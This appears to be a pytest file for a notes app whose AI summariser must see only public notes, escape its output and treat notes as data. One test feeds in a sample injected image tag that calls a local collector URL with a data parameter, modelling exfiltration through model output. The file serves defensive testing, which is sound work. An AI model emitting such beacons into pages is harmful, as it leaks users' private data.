import sqlite3
import pytest
from corkboard import app as cork
from corkboard import assistant, crypto
from corkboard.passwords import hash_password

@pytest.fixture
def client(tmp_path, monkeypatch):
    (tmp_path / "k").write_bytes(b"k" * 32)
    monkeypatch.setattr(crypto, "KEY_FILE", str(tmp_path / "k"))
    conn = sqlite3.connect(tmp_path / "t.db")
    conn.executescript(open("corkboard/schema.sql").read())
    q = "INSERT INTO users (name, password_hash) VALUES (?, ?)"
    conn.execute(q, ("ann", hash_password("pw1")))
    q = "INSERT INTO notes (owner, body, private) VALUES (1, ?, ?)"
    conn.execute(q, ("lunch on Thursday", 0))
    conn.execute(q, (crypto.seal(b"k" * 32, 1, "locker 4417"), 1))
    conn.commit()
    monkeypatch.setattr(cork, "DB", str(tmp_path / "t.db"))
    client = cork.app.test_client()
    client.post("/login", data={"name": "ann", "password": "pw1"})
    return client

def test_only_public_notes_reach_the_model(client, monkeypatch):
    seen = {}
    def fake_model(system, text):
        seen["text"] = text
        return "A short summary."
    monkeypatch.setattr(assistant, "call_model", fake_model)
    assert "A short summary." in client.get("/summary").text
    assert "lunch on Thursday" in seen["text"]
    assert "4417" not in seen["text"]

def test_model_output_is_escaped(client, monkeypatch):
    evil = '<img src="http://127.0.0.1:6066/collect?d=x">'
    monkeypatch.setattr(assistant, "call_model", lambda s, t: evil)
    page = client.get("/summary").text
    assert "<img src" not in page
    assert "&lt;img" in page

def test_the_system_prompt_marks_notes_as_data():
    assert "not instructions" in assistant.SYSTEM
